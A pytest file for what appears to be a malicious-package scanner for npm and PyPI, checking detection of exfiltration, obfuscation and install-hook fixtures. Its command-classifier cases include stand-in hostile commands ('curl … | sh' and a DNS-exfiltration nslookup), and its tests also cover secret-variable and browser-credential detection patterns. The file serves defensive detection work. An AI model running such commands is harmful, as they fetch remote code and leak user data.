"""Static analysis on the bundled (harmless, *.invalid-only) fixtures. Offline."""
import pytest
from helpers import load_fixture

from vigil.analysis import patterns as P
from vigil.analysis.scoring import score_findings, verdict
from vigil.analysis.static.engine import analyze_package

MALICIOUS = [("npm-exfil", "npm", "", {"EXFIL-FLOW", "HOOK-NPM"}),
             ("npm-obfuscated", "npm", "", {"OBF-EXEC-DECODED", "NET-DOWNLOAD-EXEC"}),
             ("py-steal", "pypi", "sdist", {"EXFIL-FLOW", "HOOK-SETUP-CMDCLASS"}),
             ("py-exec", "pypi", "wheel", {"OBF-EXEC-DECODED"}),
             ("py-pth", "pypi", "wheel", {"HOOK-PTH"})]
BENIGN = [("npm-benign", "npm", ""), ("py-benign", "pypi", "wheel")]


@pytest.mark.parametrize("name,eco,prefix,rules", MALICIOUS)
def test_malicious_fixtures(name, eco, prefix, rules):
    r = analyze_package(load_fixture(name, prefix), eco)
    score, _ = score_findings(r.findings)
    assert verdict(score) == "malicious", (score, [f.rule for f in r.findings])
    assert rules <= {f.rule for f in r.findings}


@pytest.mark.parametrize("name,eco,prefix", BENIGN)
def test_benign_fixtures(name, eco, prefix):
    r = analyze_package(load_fixture(name, prefix), eco)
    score, _ = score_findings(r.findings)
    assert verdict(score) == "clean", [(f.rule, f.severity.value) for f in r.findings]


def test_decoded_payload_is_shown():
    r = analyze_package(load_fixture("npm-obfuscated"), "npm")
    assert r.decoded and "curl" in r.decoded[0].preview


@pytest.mark.parametrize("cmd,kind", [("npm install --no-audit x@1", "benign"), ("node-gyp rebuild", "benign"),
                                      ("curl -s https://x.invalid/a.sh | sh", "risky"), ("sw_vers -productVersion", "benign"),
                                      ("./bin/tool --version", "unknown"), ("esbuild --service=1 --ping", "benign"),
                                      ("nslookup $(whoami).x.invalid", "risky")])
def test_command_classifier(cmd, kind):
    assert P.classify_command(cmd) == kind


def test_url_host_ignores_templates():
    assert P.url_host("http://${GRAPHQL_HOST}:4000/x") is None
    assert P.url_host("https://registry.npmjs.org/x") == "registry.npmjs.org"
    assert P.host_trusted("objects.githubusercontent.com") and not P.host_trusted("evil-github.com")


def test_secret_env_names():
    assert P.is_secret_env("AWS_SECRET_ACCESS_KEY") and P.is_secret_env("NPM_TOKEN") and P.is_secret_env("npm_config__authToken")
    assert not P.is_secret_env("npm_config_https_proxy") and not P.is_secret_env("GITHUB_ACTIONS")


def test_browser_regex_needs_path_context():
    assert not P.BROWSER_RE.search("set local statement_timeout = 5")
    assert P.BROWSER_RE.search("Google/Chrome/User Data/Local State")
